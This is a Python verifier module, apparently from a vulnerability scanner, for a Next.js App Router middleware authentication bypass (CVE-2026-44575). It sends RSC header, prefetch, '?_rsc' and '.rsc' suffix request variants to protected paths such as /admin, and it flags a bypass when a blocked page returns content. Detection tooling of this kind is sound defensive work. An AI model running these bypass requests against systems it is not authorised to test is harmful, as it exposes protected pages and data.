"""GHSA-267c-6grr-h53f / CVE-2026-44575 — Next.js App Router middleware
bypass via segment-prefetch (RSC transport) routes.

Affected: next >=15.2.0 <15.5.16, >=16.0.0 <16.2.5.
Patched:  15.5.16, 16.2.5.

Per advisory: ".rsc and segment-prefetch URLs can resolve to the same
page without being matched by the intended middleware rule".

This module combines:
    1. A best-effort active probe that tries the most common transport
       variants against a list of likely-protected paths.
    2. A version-based fallback when the active probe doesn't fire (the
       active probe requires knowing a protected path, and the bypass
       depends on the specific matcher configuration of the target).
"""
from __future__ import annotations

import asyncio
from typing import Optional

from .base import (
    Result,
    VersionBasedVerifier,
    build_http_request,
    parse_headers,
    parse_status_line,
    raw_send,
    response_body,
)


DEFAULT_PROTECTED_PATHS = [
    "/admin", "/admin/",
    "/dashboard", "/dashboard/",
    "/account", "/settings",
    "/api/admin",
]


# A minimal Next-Router-State-Tree.
NEXT_ROUTER_STATE_TREE = (
    "%5B%22%22%2C%7B%22children%22%3A%5B%22__PAGE__%22%2C%7B%7D%5D%7D%5D"
)


def _baseline_is_blocked(resp: str) -> bool:
    status, _ = parse_status_line(resp)
    if status in (401, 403):
        return True
    if status in (301, 302, 303, 307, 308):
        loc = parse_headers(resp).get("location", "").lower()
        return any(k in loc for k in ("login", "signin", "auth", "sso"))
    return False


def _bypass_looks_real(probe_resp: str, baseline_resp: str) -> tuple[bool, str]:
    status, _ = parse_status_line(probe_resp)
    if status not in (200, 206):
        return False, f"variant status {status}"
    body = response_body(probe_resp)
    base_body = response_body(baseline_resp)
    if len(body) < 20:
        return False, f"body too short ({len(body)})"
    if abs(len(body) - len(base_body)) < 32:
        return False, "body size matches baseline"
    headers = parse_headers(probe_resp)
    ct = headers.get("content-type", "")
    if "text/x-component" in ct:
        return True, "Content-Type: text/x-component (RSC payload)"
    if any(body.lstrip().startswith(p) for p in ("0:", "1:", "2:")):
        return True, "RSC Flight payload format"
    return True, f"200 OK with {len(body)} bytes, baseline differed"


class Verifier(VersionBasedVerifier):
    GHSA_ID = "GHSA-267c-6grr-h53f"
    CVE = "CVE-2026-44575"
    TITLE = "App Router middleware bypass via segment-prefetch / RSC"
    KIND = "auth_bypass"
    AFFECTED = ">=15.2.0 <15.5.16, >=16.0.0 <16.2.5"
    PATCHED = "15.5.16, 16.2.5"

    def __init__(self, *args, probe_path: Optional[str] = None, **kwargs):
        super().__init__(*args, **kwargs)
        self.probe_path_override = probe_path

    def active_probe(self, target, host, port, is_tls, host_header):
        paths = ([self.probe_path_override]
                 if self.probe_path_override
                 else list(DEFAULT_PROTECTED_PATHS))

        async def _send(path: str, headers: dict):
            payload = build_http_request("GET", path, host_header,
                                         headers=headers)
            resp, _ = await raw_send(host, port, is_tls, payload,
                                     self.timeout, self.insecure)
            return resp

        async def _run():
            for path in paths:
                baseline = await _send(path, {})
                if not _baseline_is_blocked(baseline):
                    continue
                variants = [
                    ("RSC header", path,
                     {"RSC": "1",
                      "Next-Router-State-Tree": NEXT_ROUTER_STATE_TREE}),
                    ("RSC prefetch", path,
                     {"RSC": "1", "Next-Router-Prefetch": "1",
                      "Next-Router-State-Tree": NEXT_ROUTER_STATE_TREE}),
                    ("?_rsc query",
                     f"{path}{'&' if '?' in path else '?'}_rsc=1", {}),
                    ((".rsc suffix" if not path.endswith("/") else None),
                     (f"{path}.rsc" if not path.endswith("/") else None),
                     {}),
                ]
                for label, var_path, var_headers in variants:
                    if label is None:
                        continue
                    resp = await _send(var_path, var_headers)
                    ok, why = _bypass_looks_real(resp, baseline)
                    if ok:
                        return {
                            "path": path,
                            "variant": label,
                            "var_path": var_path,
                            "baseline_status": parse_status_line(baseline)[0],
                            "bypass_status": parse_status_line(resp)[0],
                            "why": why,
                        }
            return None

        try:
            hit = asyncio.run(_run())
        except Exception:
            return None
        if hit:
            return Result.vulnerable(
                self.GHSA_ID, self.CVE, target,
                evidence=(f"{hit['variant']} on {hit['path']}: "
                          f"{hit['baseline_status']}→{hit['bypass_status']} "
                          f"— {hit['why']}"),
                impact_confirmed=True,
                confidence="certain",
                extras=hit,
            )
        return None
